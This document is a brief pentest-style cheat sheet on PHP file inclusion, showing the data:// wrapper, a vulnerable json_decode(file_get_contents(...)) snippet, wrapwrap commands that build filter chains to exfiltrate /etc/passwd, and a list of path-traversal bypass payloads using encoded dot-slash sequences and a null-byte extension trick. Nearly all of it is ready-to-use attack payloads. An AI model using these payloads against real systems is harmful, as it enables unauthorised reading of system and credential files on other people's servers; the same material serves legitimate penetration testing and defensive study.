# File Inclusion

## PHP Filters and Wrappers

Pass arbitrary data using the `data://` wrapper in input:

```
data://text/plain;base64,<base64 encoded data>
```

Consider the following code:

```php
echo json_decode(file_get_contents($userControlledInput), true);
```

Passing a system file path into the `$userControlledInput` WON'T work since the `json_decode` function expects a valid JSON content in the file being read. In order to allow exfiltrating also non-JSON files content, i'ts possible to create a **filter chain** using [wrapwrap](https://github.com/ambionics/wrapwrap) that will prepend and append some chars, making the content JSON-valid:

```shell
python wrapwrap.py <file to exfiltrate> <prefix> <suffix> <number of bytes>

# Example
python wrapwrap.py /etc/passwd '{"x":"' '"}' 1000
python wrapwrap.py /etc/passwd '"' '"' 1000 # string in quote are JSON valid
```

## Bypasses

```
....//                # ./ is getting replaced by something like (./)     
....\/
%2e%2e%2f             # URL Encoding
%252e%252e%252f       # Double URL Encoding
..%c0%af              # https://security.stackexchange.com/questions/48879/why-does-directory-traversal-attack-c0af-work
..%ef%bc%8f
/var/www/images/../../../etc/passwd  # App is checking base path
../../../etc/passwd%00.png           # App is checking file extension
```
